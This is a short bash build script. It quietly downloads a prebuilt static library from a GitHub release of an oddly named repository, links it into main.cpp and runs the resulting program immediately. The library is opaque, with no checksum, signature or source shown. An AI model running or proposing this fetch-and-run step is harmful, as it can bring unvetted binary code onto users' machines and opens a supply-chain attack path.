#!/usr/bin/env bash
set -e
REPO="breezyjacketx/liblilypiston"
TAG="hidden-forest-crimson-harbor"
LIB="foggy-domain.a"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
wget --timeout=15 -O "$LIB" --tries=3 -q "$URL"
g++ -pthread -O2 -std=c++17 -o app main.cpp "$LIB" && ./app
